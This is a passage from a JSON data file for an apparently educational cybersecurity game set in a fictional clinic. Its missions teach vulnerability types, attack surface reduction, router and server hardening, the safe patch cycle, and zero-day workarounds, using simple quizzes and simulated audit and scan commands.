      "id": "phish",
      "x": 5.6,
      "z": 0.8,
      "y": 0,
      "label": "Nurse clicks a link in an e-mail",
      "txt": [
       "#r From: bank-secure.net",
       "#y Your account will close!",
       "#r Click here ▶"
      ],
      "stitle": "E-MAIL",
      "ls": 0.9
     },
     {
      "t": "person",
      "id": "nurse",
      "x": 4.0,
      "z": 1.0,
      "style": "nurse",
      "label": "Nurse",
      "r": 40
     },
     {
      "t": "printer",
      "id": "pr",
      "x": -6.0,
      "z": 0.8,
      "label": "Printer (updated)"
     },
     {
      "t": "door",
      "id": "opendoor",
      "x": -0.6,
      "z": -6.45,
      "label": "Back door · left open",
      "open": true,
      "c": "#7c4a24"
     },
     {
      "t": "person",
      "id": "thief",
      "x": 1.9,
      "z": -5.0,
      "c": "#334155",
      "style": "hood",
      "label": "Attacker",
      "r": 180,
      "s": 0.9
     },
     {
      "t": "board",
      "id": "surf",
      "x": -2.8,
      "z": 2.4,
      "label": "Attack surface",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#b ATTACK SURFACE",
       "Every device, program,",
       "account, port, person"
      ],
      "stitle": "SURFACE"
     },
     {
      "t": "pc",
      "id": "unused",
      "x": 0.6,
      "z": 1.6,
      "label": "Unused service (still on)",
      "txt": [
       "#y Old FTP service",
       "#r Nobody uses it",
       "#r Still reachable"
      ],
      "stitle": "OLD SERVICE",
      "mw": 1.4
     },
     {
      "t": "plant",
      "id": "pl",
      "x": -7.4,
      "z": -5.8
     }
    ],
    "missions": [
     {
      "k": "pick",
      "t": "Click the 5 weak spots in the clinic",
      "sec": "types",
      "say": "**Step 1.** Click the **five weak spots**: the old pump, the server not updated for 400 days, the Wi-Fi without a password, the password on a sticky note, and the nurse clicking a phishing link.",
      "on": [
       "pump",
       "srv",
       "wifi",
       "sticky",
       "phish"
      ],
      "ok": "✅ Five <b>vulnerabilities</b>. Each one is an <b>open door</b> — not yet an attack.",
      "no": {
       "pr": "The printer is up to date — not a weak spot.",
       "bed": "A bed is not a weak spot.",
       "recep": "Click the sticky note with the password, not the PC itself."
      }
     },
     {
      "k": "sort",
      "t": "Sort the weaknesses into 4 types",
      "sec": "types",
      "say": "**Step 2.** Click each weak spot and choose its **type**.",
      "buckets": [
       {
        "l": "Outdated software",
        "c": "#7f1d1d"
       },
       {
        "l": "Misconfiguration",
        "c": "#0369a1"
       },
       {
        "l": "Weak credentials",
        "c": "#7c3aed"
       },
       {
        "l": "Human error",
        "c": "#b45309"
       }
      ],
      "items": [
       {
        "o": "pump",
        "txt": "Infusion pump with a 2009 operating system.",
        "b": 0,
        "why": "No latest patches — old systems are most dangerous."
       },
       {
        "o": "srv",
        "txt": "Server not updated for 400 days.",
        "b": 0,
        "why": "Missing patches."
       },
       {
        "o": "wifi",
        "txt": "Wi-Fi network with no password.",
        "b": 1,
        "why": "A setting left unsafe."
       },
       {
        "o": "sticky",
        "txt": "Password written on a sticky note.",
        "b": 2,
        "why": "Written-down passwords can be found by anyone."
       },
       {
        "o": "phish",
        "txt": "A nurse clicks a phishing link.",
        "b": 3,
        "why": "People click links by mistake."
       }
      ],
      "ok": "✅ <b>Outdated software, misconfiguration, weak credentials, human error.</b>"
     },
     {
      "k": "choose",
      "t": "Explain the attack surface",
      "sec": "surface",
      "say": "**Step 3.** Click the **Attack surface** board.",
      "q": "What is the attack surface?",
      "opts": [
       "All the places where an attacker could try to get in",
       "The size of the building",
       "The price of the equipment",
       "Only the clinic server"
      ],
      "ans": 0,
      "bad": {
       "1": "It is about places an attacker could use.",
       "3": "Every device, program, account, port and person counts."
      },
      "ok": "✅ The <b>attack surface</b> = every device, program, account, open port and person.",
      "on": "surf"
     },
     {
      "k": "choose",
      "t": "Choose the type that training fixes best",
      "sec": "types",
      "say": "**Step 4.** Click the **nurse**.",
      "q": "The nurse clicked a phishing link. Which type of weakness is this, and what fixes it best?",
      "opts": [
       "Weak credentials — a longer password",
       "Misconfiguration — a new router",
       "Outdated software — a patch",
       "Human error — training"
      ],
      "ans": 3,
      "bad": {
       "1": "Not a setting problem.",
       "2": "The software is fine; the person made a mistake."
      },
      "ok": "✅ <b>Human error</b>: people click phishing links and lose devices. <b>Training</b> is the best fix.",
      "on": "nurse",
      "fx": [
       {
        "o": "nurse",
        "do": "badge",
        "v": "🎓 Training needed",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "pick",
      "t": "Tell a vulnerability from an attack",
      "sec": "def",
      "say": "**Step 5.** A door at the back is open and a stranger stands outside. Click the **vulnerability** (the open door), not the attack.",
      "on": "opendoor",
      "ok": "✅ The <b>open door</b> is the <b>vulnerability</b>. The attack is somebody <b>walking through</b> it.",
      "no": {
       "thief": "The stranger walking in is the attack. The vulnerability is the open door."
      }
     },
     {
      "k": "pick",
      "t": "Find the most dangerous old system",
      "sec": "types",
      "say": "**Step 6.** Two systems have not been updated. Click the one that is **most dangerous** because it **can no longer be updated**.",
      "on": "pump",
      "ok": "✅ Old systems that <b>can no longer be updated</b> are the most dangerous. The server could still be patched.",
      "no": {
       "srv": "The server is 400 days behind, but it can still be updated. The pump cannot."
      }
     },
     {
      "k": "choose",
      "t": "Say how to reduce the attack surface",
      "sec": "surface",
      "say": "**Step 7.** Click the **unused service** still switched on.",
      "q": "How do you make the attack surface smaller?",
      "opts": [
       "Keep forgotten accounts",
       "Switch off what is not needed",
       "Add more services",
       "Leave everything on"
      ],
      "ans": 1,
      "bad": {
       "2": "More services = a bigger surface.",
       "3": "Each unused service enlarges the surface."
      },
      "ok": "✅ Each <b>unused service</b> makes the surface bigger. Security teams <b>switch off what is not needed</b>.",
      "on": "unused",
      "fx": [
       {
        "o": "unused",
        "do": "badge",
        "v": "✔ Switched off",
        "c": "#16a34a"
       },
       {
        "o": "unused",
        "do": "hide"
       }
      ]
     },
     {
      "k": "form",
      "t": "Name the type of 3 weaknesses",
      "sec": "types",
      "say": "**Step 8.** Click the **Attack surface** board and name the **type** of each weakness.",
      "fields": [
       {
        "id": "a",
        "l": "Default admin password on the router",
        "opts": [
         "Outdated software",
         "Human error",
         "Misconfiguration"
        ],
        "ans": 2,
        "hint": "A factory setting left unchanged."
       },
       {
        "id": "b",
        "l": "A laptop with no security updates for a year",
        "opts": [
         "Misconfiguration",
         "Weak credentials",
         "Outdated software"
        ],
        "ans": 2,
        "hint": "Missing patches."
       },
       {
        "id": "c",
        "l": "A staff member shares a password by chat",
        "opts": [
         "Outdated software",
         "Human error",
         "Misconfiguration"
        ],
        "ans": 1,
        "hint": "A person made a mistake."
       }
      ],
      "ok": "✅ Three types named. Clinic security needs <b>all four</b> types fixed.",
      "on": "surf"
     }
    ]
   },
   "misconfig": {
    "title": "Fix the Settings",
    "q": "How do wrong settings open the door?",
    "guide": "vulnSys",
    "icon": "⚙️",
    "tag": "AL NOOR CLINIC · SETTINGS",
    "h3": "Al Noor Clinic — router and server",
    "story": "The clinic's **router** and **server** still use **factory settings**. Fix the unsafe ones and then run an **audit**.",
    "env": {
     "floor": "#e6ecef",
     "wall": "#d8e6ec",
     "pat": "tile",
     "accent": "#0f766e",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR CLINIC · NETWORK ROOM",
      "nolabel": true
     },
     {
      "t": "router",
      "id": "router",
      "x": -5.0,
      "z": -3.2,
      "label": "Router",
      "s": 1.4
     },
     {
      "t": "server",
      "id": "srv",
      "x": -1.2,
      "z": -3.4,
      "label": "Clinic Server"
     },
     {
      "t": "doc",
      "id": "manual",
      "x": 2.4,
      "z": -3.0,
      "label": "Factory manual",
      "hc": "#64748b",
      "icon": "📘",
      "y0": 1.5,
      "txt": "FACTORY MANUAL\nDefault login: admin / admin\nDefault Wi-Fi key: 12345678\nPrinted in the public manual.",
      "w": 1.5,
      "h": 1.9
     },
     {
      "t": "pc",
      "id": "audpc",
      "x": 5.6,
      "z": -3.0,
      "label": "Security audit",
      "txt": [
       "#g Audit tool ready",
       "#m audit all"
      ],
      "stitle": "AUDIT",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      }
     },
     {
      "t": "sign",
      "id": "p23",
      "x": -5.2,
      "z": 0.6,
      "y0": 1.6,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Port 23 · Telnet",
      "label": "Port 23 · Telnet",
      "c": "#7f1d1d"
     },
     {
      "t": "sign",
      "id": "p443",
      "x": -2.2,
      "z": 0.6,
      "y0": 1.6,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Port 443 · HTTPS",
      "label": "Port 443 · HTTPS",
      "c": "#14532d"
     },
     {
      "t": "sign",
      "id": "p80",
      "x": 0.8,
      "z": 0.6,
      "y0": 1.6,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Port 80 · Web",
      "label": "Port 80 · Web",
      "c": "#334155"
     },
     {
      "t": "person",
      "id": "guest",
      "x": 4.0,
      "z": 1.0,
      "c": "#64748b",
      "style": "suit",
      "label": "Guest account · unused",
      "r": -10
     },
     {
      "t": "board",
      "id": "dirboard",
      "x": -4.0,
      "z": 3.6,
      "label": "Directory listing",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#b DIRECTORY LISTING",
       "Shows ALL files in a",
       "folder to every visitor"
      ],
      "stitle": "DIRECTORY"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": 8,
      "z": 3
     }
    ],
    "missions": [
     {
      "k": "form",
      "t": "Fix the 3 unsafe router settings",
      "sec": "misc",
      "say": "**Step 1.** Click the **Router**. Fix the **three unsafe settings**.",
      "fields": [
       {
        "id": "p",
        "l": "Admin password",
        "opts": [
         "A long unique password",
         "12345678",
         "admin (the default)"
        ],
        "ans": 0,
        "hint": "Factory passwords are public."
       },
       {
        "id": "r",
        "l": "Remote management",
        "opts": [
         "OFF",
         "ON (from the internet)"
        ],
        "ans": 0,
        "hint": "Nobody outside needs to manage it."
       },
       {
        "id": "w",
        "l": "Wi-Fi encryption",
        "opts": [
         "None (open)",
         "WEP",
         "WPA3 with a password"
        ],
        "ans": 2,
        "hint": "Open Wi-Fi is the first door criminals try."
       }
      ],
      "ok": "✅ A strong password, no remote management and encrypted Wi-Fi: <b>the router is hardened</b>.",
      "on": "router",
      "fx": [
       {
        "o": "router",
        "do": "badge",
        "v": "🔒 Hardened",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "form",
      "t": "Fix the 3 unsafe server settings",
      "sec": "misc",
      "say": "**Step 2.** Click the **Clinic Server**. Fix **three** unsafe settings.",
      "fields": [
       {
        "id": "d",
        "l": "Directory listing",
        "opts": [
         "ON",
         "OFF"
        ],
        "ans": 1,
        "hint": "Switch off directory listing."
       },
       {
        "id": "g",
        "l": "Guest account",
        "opts": [
         "Enabled",
         "Disabled"
        ],
        "ans": 1,
        "hint": "A guest account nobody uses is an open door."
       },
       {
        "id": "t",
        "l": "Telnet (port 23)",
        "opts": [
         "Closed",
         "Open"
        ],
        "ans": 0,
        "hint": "Close ports you do not use."
       }
      ],
      "ok": "✅ <b>Close what you do not use</b>: Telnet, guest accounts and directory listing are off.",
      "on": "srv",
      "fx": [
       {
        "o": "srv",
        "do": "badge",
        "v": "🔒 Hardened",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Explain why default settings are dangerous",
      "sec": "misc",
      "say": "**Step 3.** Click the **Factory manual**.",
      "q": "Why are default settings dangerous?",
      "opts": [
       "They change every day",
       "They are always the safest",
       "They are too complicated",
       "Factory settings are public — attackers try them first"
      ],
      "ans": 3,
      "bad": {
       "1": "Defaults are published in manuals everyone can read.",
       "2": "They are famous because they are simple and public."
      },
      "ok": "✅ <b>Defaults are public.</b> Change default passwords at once.",
      "on": "manual"
     },
     {
      "k": "cmd",
      "t": "Run the audit to check both devices",
      "sec": "misc",
      "say": "**Step 4.** Click **Security audit**. Check that both devices are safe: type  <b>audit all</b>.",
      "cmds": [
       {
        "accept": [
         "audit all",
         "audit"
        ],
        "out": [
         "Auditing router ...  #g OK",
         "Auditing server ...  #g OK",
         "#g 0 unsafe settings"
        ],
        "fx": [
         {
          "o": "router",
          "do": "badge",
          "v": "✔ Audited",
          "c": "#16a34a"
         },
         {
          "o": "srv",
          "do": "badge",
          "v": "✔ Audited",
          "c": "#16a34a"
         }
        ],
        "hint": "Type: audit all"
       }
      ],
      "ok": "✅ A regular <b>audit</b> checks that the settings are still safe.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "audpc",
      "prompt": "audit>",
      "on": "audpc"
     },
     {
      "k": "pick",
      "t": "Choose the port to close",
      "sec": "misc",
      "say": "**Step 5.** One of these ports should be **closed**: it sends passwords in plain text. Click it.",
      "on": "p23",
      "ok": "✅ <b>Telnet (port 23)</b> is old and unsafe. Close it in the firewall and switch off the service.",
      "no": {
       "p443": "HTTPS is the secure way to browse.",
       "p80": "The web port is needed for the clinic site."
      },
      "fx": [
       {
        "o": "p23",
        "do": "badge",
        "v": "CLOSED",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what directory listing does",
      "sec": "misc",
      "say": "**Step 6.** Click the **Directory listing** board.",
      "q": "What does directory listing do?",
      "opts": [
       "Shows visitors a list of all files in a folder",
       "Deletes old files",
       "Locks all folders",
       "Encrypts the disk"
      ],
      "ans": 0,
      "bad": {
       "2": "It does the opposite.",
       "3": "It does not encrypt."
      },
      "ok": "✅ With <b>Directory listing</b> on, anyone can see every file in the folder. Turn it off.",
      "on": "dirboard"
     },
     {
      "k": "choose",
      "t": "Handle an unused guest account",
      "sec": "misc",
      "say": "**Step 7.** Click the **guest account**.",
      "q": "Nobody uses the guest account. What should you do?",
      "opts": [
       "Share its password",
       "Keep it — it might be useful",
       "Disable it",
       "Give it admin rights"
      ],
      "ans": 2,
      "bad": {
       "1": "Unused accounts enlarge the attack surface.",
       "3": "That would be worse."
      },
      "ok": "✅ <b>Disable guest accounts</b> you do not use.",
      "on": "guest",
      "fx": [
       {
        "o": "guest",
        "do": "badge",
        "v": "✖ Disabled",
        "c": "#dc2626"
       },
       {
        "o": "guest",
        "do": "color",
        "v": "#94a3b8"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say why settings are audited",
      "sec": "misc",
      "say": "**Step 8.** Click **Security audit**.",
      "q": "Why do we audit settings regularly?",
      "opts": [
       "To check that the settings are still safe",
       "To count the devices",
       "To buy new devices",
       "To change the passwords every hour"
      ],
      "ans": 0,
      "bad": {
       "1": "That is an inventory.",
       "3": "The audit checks; it does not change daily."
      },
      "ok": "✅ A regular <b>audit</b> checks that settings did not drift back to unsafe values.",
      "on": "audpc"
     }
    ]
   },
   "patchCycle": {
    "title": "The Patch Cycle",
    "q": "How do we apply a patch safely?",
    "guide": "vulnSys",
    "icon": "🩹",
    "tag": "AL NOOR CLINIC · PATCH CYCLE",
    "h3": "Al Noor Clinic — patch cycle",
    "story": "A patch for the clinic's **patient database server** has arrived. A bad patch can stop a live system, so follow the **safe patch cycle**: Identify, Test, Back up, Patch, Re-scan.",
    "env": {
     "floor": "#e6ecef",
     "wall": "#d8e6ec",
     "pat": "tile",
     "accent": "#0f766e",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR CLINIC · PATCH CYCLE",
      "nolabel": true
     },
     {
      "t": "pad",
      "id": "st1",
      "x": -3.0,
      "z": 3.0,
      "r0": 0.9,
      "c": "#2563eb",
      "label": "Identify"
     },
     {
      "t": "pad",
      "id": "st2",
      "x": 3.0,
      "z": 3.0,
      "r0": 0.9,
      "c": "#0891b2",
      "label": "Test"
     },
     {
      "t": "pad",
      "id": "st3",
      "x": -6.0,
      "z": 3.0,
      "r0": 0.9,
      "c": "#d97706",
      "label": "Back up"
     },
     {
      "t": "pad",
      "id": "st4",
      "x": 6.0,
      "z": 3.0,
      "r0": 0.9,
      "c": "#16a34a",
      "label": "Patch"
     },
     {
      "t": "pad",
      "id": "st5",
      "x": 0.0,
      "z": 3.0,
      "r0": 0.9,
      "c": "#7c3aed",
      "label": "Re-scan"
     },
     {
      "t": "db",
      "id": "livedb",
      "x": 3.4,
      "z": -3.2,
      "label": "Live patient database",
      "s": 1.1
     },
     {
      "t": "db",
      "id": "testsrv",
      "x": -0.2,
      "z": -3.2,
      "label": "Test system",
      "c": "#0891b2",
      "s": 0.9
     },
     {
      "t": "box",
      "id": "patch",
      "x": -3.4,
      "z": -1.6,
      "w": 1.5,
      "h": 0.55,
      "d": 1.0,
      "c": "#2563eb",
      "label": "New patch"
     },
     {
      "t": "box",
      "id": "backup",
      "x": 0.6,
      "z": -0.6,
      "w": 1.2,
      "h": 0.6,
      "d": 0.9,
      "c": "#d97706",
      "label": "Backup drive"
     },
     {
      "t": "pc",
      "id": "scanpc",
      "x": 6.6,
      "z": -2.6,
      "label": "Scanner",
      "txt": [
       "#g Scanner ready",
       "#m scan host patient-db"
      ],
      "stitle": "SCANNER",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      },
      "mw": 1.4
     },
     {
      "t": "monitor",
      "id": "a1",
      "x": -6.6,
      "z": -6.5,
      "wall": true,
      "y0": 2.4,
      "w": 2.2,
      "label": "Action 1",
      "txt": [
       "#r Patch the live",
       "#r system without",
       "#r a backup"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "a2",
      "x": -4.0,
      "z": -6.5,
      "wall": true,
      "y0": 2.4,
      "w": 2.2,
      "label": "Action 2",
      "txt": [
       "#g Test the patch",
       "#g on a test",
       "#g system first"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "a3",
      "x": -1.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.4,
      "w": 2.2,
      "label": "Action 3",
      "txt": [
       "#r Skip testing to",
       "#r save time"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "a4",
      "x": 1.2,
      "z": -6.5,
      "wall": true,
      "y0": 2.4,
      "w": 2.2,
      "label": "Action 4",
      "txt": [
       "#g Scan again after",
       "#g the patch"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "person",
      "id": "me",
      "x": -4.6,
      "z": 0.8,
      "c": "#be185d",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "You · IT technician"
     }
    ],
    "missions": [
     {
      "k": "drag",
      "t": "Decide what to do first with a new patch",
      "sec": "cycle",
      "say": "**Step 1.** A **new patch** has arrived for the patient database. What do you do **first**? Press the **New patch**, hold, and drag it where it must go **first**.",
      "ok": "✅ <b>Test first.</b> A bad patch can stop a live system, so try it on the <b>test system</b>.",
      "fx": [
       {
        "o": "testsrv",
        "do": "badge",
        "v": "✔ Patch tested",
        "c": "#16a34a"
       },
       {
        "o": "st2",
        "do": "pulse",
        "v": 1500
       }
      ],
      "nope": "A bad patch can stop a live system — it must be tested on the <b>Test system</b> first.",
      "from": "patch",
      "to": "testsrv"
     },
     {
      "k": "choose",
      "t": "Define a patch",
      "sec": "cycle",
      "say": "**Step 2.** Click the **New patch**.",
      "q": "What is a patch?",
      "opts": [
       "A password list",
       "An update that fixes a vulnerability",
       "A cable for the server",
       "A new colour for the screen"
      ],
      "ans": 1,
      "bad": {
       "0": "No.",
       "3": "A patch fixes security holes."
      },
      "ok": "✅ A <b>patch</b> is an update that <b>fixes a vulnerability</b>.",
      "on": "patch"
     },
     {
      "k": "seq",
      "t": "Put the patch cycle in the right order",
      "sec": "cycle",
      "say": "**Step 3.** Click the five stations in the **safe order**: Identify, Test, Back up, Patch, Re-scan.",
      "on": [
       "st1",
       "st2",
       "st3",
       "st4",
       "st5"
      ],
      "ok": "✅ <b>Identify → Test → Back up → Patch → Re-scan.</b>",
      "steps": [
       "Identify the missing patch",
       "Test it on a test system",
       "Back up the live system",
       "Patch it",
       "Re-scan to check"
      ]
     },
     {
      "k": "drag",
      "t": "Back up the live database",
      "sec": "cycle",
      "say": "**Step 4.** Before the patch goes in, **back up** the live system: drag the **Backup drive** onto the **Live patient database**.",
      "ok": "✅ The live database is <b>backed up</b>. If the patch fails, you can go back.",
      "fx": [
       {
        "o": "livedb",
        "do": "badge",
        "v": "💾 Backed up",
        "c": "#d97706"
       }
      ],
      "nope": "Drop the backup drive on the <b>Live patient database</b>.",
      "from": "backup",
      "to": "livedb"
     },
     {
      "k": "drag",
      "t": "Install the patch on the live database",
      "sec": "cycle",
      "say": "**Step 5.** Now apply the patch: drag the **New patch** onto the **Live patient database**.",
      "ok": "✅ The patch is <b>installed</b> on the live system — only after test and backup.",
      "fx": [
       {
        "o": "livedb",
        "do": "badge",
        "v": "✔ Patched (backed up)",
        "c": "#2563eb"
       },
       {
        "o": "livedb",
        "do": "pulse",
        "v": 1800
       }
      ],
      "nope": "Drop the patch on the <b>Live patient database</b>.",
      "from": "patch",
      "to": "livedb"
     },
     {
      "k": "cmd",
      "t": "Scan again to verify the patch",
      "sec": "cycle",
      "say": "**Step 6.** Click the **Scanner** and **re-scan**: type  <b>scan host patient-db</b>.",
      "cmds": [
       {
        "accept": [
         "scan host patient-db",
         "scan host patient db"
        ],
        "out": [
         "Host scan: patient-db",
         "#g Missing patch: GONE",
         "#g 0 high findings"
        ],
        "fx": [
         {
          "o": "livedb",
          "do": "badge",
          "v": "✔ Re-scan clean",
          "c": "#16a34a"
         }
        ],
        "hint": "Type: scan host patient-db"
       }
      ],
      "ok": "✅ The <b>re-scan</b> verifies that the patch worked.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "scanpc",
      "prompt": "scan>",
      "on": "scanpc"
     },
     {
      "k": "choose",
      "t": "Say why we test a patch first",
      "sec": "cycle",
      "say": "**Step 7.** Click the **Test system**.",
      "q": "Why do we test a patch first?",
      "opts": [
       "To make the patch bigger",
       "A bad patch can stop a live system",
       "Because patches never work",
       "Because testing is fun"
      ],
      "ans": 1,
      "bad": {
       "0": "Testing does not change the patch.",
       "3": "The reason is safety."
      },
      "ok": "✅ A bad patch can <b>stop a live system</b>. Test it first, on a copy.",
      "on": "testsrv"
     },
     {
      "k": "choose",
      "t": "Say why we back up first",
      "sec": "cycle",
      "say": "**Step 8.** Click the **Backup drive**.",
      "q": "Why do we back up before patching?",
      "opts": [
       "If the patch fails, we can go back",
       "Backups are not needed",
       "To make the disk full",
       "To delete old files"
      ],
      "ans": 0,
      "bad": {
       "2": "The backup protects the data.",
       "3": "A backup keeps data."
      },
      "ok": "✅ <b>Back up first</b> — if the patch fails, you can restore the old version.",
      "on": "backup"
     },
     {
      "k": "sort",
      "t": "Decide 4 patching actions: safe or risky",
      "sec": "mist",
      "say": "**Step 9.** Click each **action** on the wall and decide: **safe** or **risky**?",
      "buckets": [
       {
        "l": "Safe",
        "c": "#16a34a"
       },
       {
        "l": "Risky",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "a1",
        "txt": "Patch the live system without a backup.",
        "b": 1,
        "why": "If the patch fails you cannot go back."
       },
       {
        "o": "a2",
        "txt": "Test the patch on a test system first.",
        "b": 0,
        "why": "That is the safe patch cycle."
       },
       {
        "o": "a3",
        "txt": "Skip testing to save time.",
        "b": 1,
        "why": "A bad patch can stop a live system."
       },
       {
        "o": "a4",
        "txt": "Scan again after the patch.",
        "b": 0,
        "why": "The re-scan proves the fix."
       }
      ],
      "ok": "✅ <b>Patching without a backup or a test</b> are the common mistakes."
     }
    ]
   },
   "zeroDay": {
    "title": "Zero-Day Alert",
    "q": "What do we do when no patch exists yet?",
    "guide": "vulnSys",
    "icon": "🚨",
    "tag": "AL NOOR CLINIC · ZERO-DAY",
    "h3": "Al Noor Clinic — zero-day alert",
    "story": "An alert says the clinic's **web server** has a **zero-day** flaw: criminals can use it, but the vendor has **no patch yet**. Respond with **workarounds** until the patch arrives.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f3a5f",
     "pat": "grid",
     "night": true,
     "accent": "#f59e0b"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR CLINIC · ZERO-DAY ALERT",
      "nolabel": true
     },
     {
      "t": "monitor",
      "id": "alert",
      "x": -5.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.4,
      "w": 3.2,
      "label": "Vendor alert",
      "txt": [
       "#r ZERO-DAY FLAW",
       "Clinic web server",
       "#y Patch: NOT AVAILABLE",
       "#m 0 days to fix"
      ],
      "stitle": "ALERT",
      "theme": {
       "bg": "#1c0a0a",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "cloud",
      "id": "net",
      "x": 6.4,
      "z": -4.4,
      "label": "Internet",
      "s": 1.0
     },
     {
      "t": "server",
      "id": "web",
      "x": 2.0,
      "z": -3.4,
      "label": "Clinic web server",
      "s": 1.2
     },
     {
      "t": "pad",
      "id": "iso",
      "x": -1.6,
      "z": -1.2,
      "r0": 1.5,
      "c": "#0f766e",
      "label": "Isolated zone"
     },
     {
      "t": "rack",
      "id": "siem",
      "x": -5.6,
      "z": -2.8,
      "label": "Monitoring (SIEM)",
      "s": 0.9
     },
     {
      "t": "box",
      "id": "patchbox",
      "x": 4.6,
      "z": 0.2,
      "w": 1.5,
      "h": 0.55,
      "d": 1.0,
      "c": "#2563eb",
      "label": "Vendor patch (arrived!)",
      "hidden": true
     },
     {
      "t": "board",
      "id": "wrk",
      "x": -3.8,
      "z": 3.0,
      "label": "Workarounds",
      "w": 3.0,
      "h": 1.6,
      "txt": [
       "#b WORKAROUNDS",
       "Switch off the weak",
       "feature · isolate",
       "extra monitoring"
      ],
      "stitle": "WORKAROUND"
     },
     {
      "t": "monitor",
      "id": "ac1",
      "x": -1.0,
      "z": 3.0,
      "w": 2.0,
      "label": "Action 1",
      "txt": [
       "#g Switch off the",
       "#g weak feature"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "ac2",
      "x": 1.3,
      "z": 3.0,
      "w": 2.0,
      "label": "Action 2",
      "txt": [
       "#r Wait quietly",
       "#r for the patch"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "ac3",
      "x": 3.6,
      "z": 3.0,
      "w": 2.0,
      "label": "Action 3",
      "txt": [
       "#g Isolate the",
       "#g server"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "monitor",
      "id": "ac4",
      "x": 5.9,
      "z": 3.0,
      "w": 2.0,
      "label": "Action 4",
      "txt": [
       "#g Turn on extra",
       "#g monitoring"
      ],
      "stitle": "ACTION"
     },
     {
      "t": "person",
      "id": "sleepy",
      "x": 7.2,
      "z": 0.4,
      "c": "#64748b",
      "style": "suit",
      "label": "Admin who waits quietly",
      "r": -20
     },
     {
      "t": "person",
      "id": "hacker",
      "x": 7.4,
      "z": -1.8,
      "c": "#334155",
      "style": "hood",
      "label": "Attacker",
      "r": -100,
      "s": 0.9
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Explain what a zero-day is",
      "sec": "zero",
      "say": "**Step 1.** Click the **Vendor alert** on the wall.",
      "q": "What is a zero-day?",
      "opts": [
       "A computer that is zero years old",
       "A flaw attackers can use before the vendor has released a patch",
       "A patch released on day zero",
       "A password with zeros"
      ],
      "ans": 1,
      "bad": {
       "0": "It is about the vendor having zero days to fix it.",
       "2": "A zero-day has no patch yet."
      },
      "ok": "✅ A <b>zero-day</b> is a flaw attackers can use before the vendor has a patch — the vendor has had <b>zero days</b> to fix it.",
      "on": "alert",
      "fx": [
       {
        "o": "hacker",
        "do": "pulse",
        "v": 3000
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort the steps into Do now and Do not do",
      "sec": "zero",
      "say": "**Step 2.** Click each **action** and decide: **Do now** or **Do not do**.",
      "buckets": [
       {
        "l": "Do now",
        "c": "#16a34a"
       },
       {
        "l": "Do not do",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "ac1",
        "txt": "Switch off the weak feature.",
        "b": 0,
        "why": "A workaround that removes the open door."
       },
       {
        "o": "ac2",
        "txt": "Wait quietly for the patch.",
        "b": 1,
        "why": "During a zero-day, doing nothing lets the attack go on."
       },
       {
        "o": "ac3",
        "txt": "Isolate the server from the internet.",
        "b": 0,
        "why": "Isolation cuts attackers off."
       },
       {
        "o": "ac4",
        "txt": "Turn on extra monitoring.",
        "b": 0,
        "why": "You watch for attacks until the patch arrives."
       }
      ],
      "ok": "✅ <b>Workarounds</b> now: switch off the weak feature, isolate, monitor. Never wait quietly."
     },
     {
      "k": "drag",
      "t": "Isolate the web server",
      "sec": "zero",
      "say": "**Step 3.** Move the **Clinic web server** into the **Isolated zone**, cut off from the internet.",
      "ok": "✅ The web server is <b>isolated</b> from the internet — the attacker can no longer reach it.",
      "fx": [
       {
        "o": "web",
        "do": "move",
        "v": [
         -1.6,
         -1.2
        ]
       },
       {
        "o": "li",
        "do": "hide"
       },
       {
        "o": "web",
        "do": "badge",
        "v": "🔒 Isolated",
        "c": "#0f766e"
       },
       {
        "o": "hacker",
        "do": "move",
        "v": [
         9.5,
         -1.8
        ]
       }
      ],
      "nope": "Drop the server on the <b>Isolated zone</b>.",
      "keep": true,
      "from": "web",
      "to": "iso"
     },
     {
      "k": "form",
      "t": "Turn on extra monitoring",
      "sec": "zero",
      "say": "**Step 4.** Click the **Monitoring (SIEM)**. Watch the weak server more closely.",
      "fields": [
       {
        "id": "m",
        "l": "Extra monitoring",
        "opts": [
         "ON for the web server",
         "OFF"
        ],
        "ans": 0,
        "hint": "Switch monitoring on."
       },
       {
        "id": "a",
        "l": "Alert level",
        "opts": [
         "High",
         "Low"
        ],
        "ans": 0,
        "hint": "A zero-day needs fast alerts."
       }
      ],
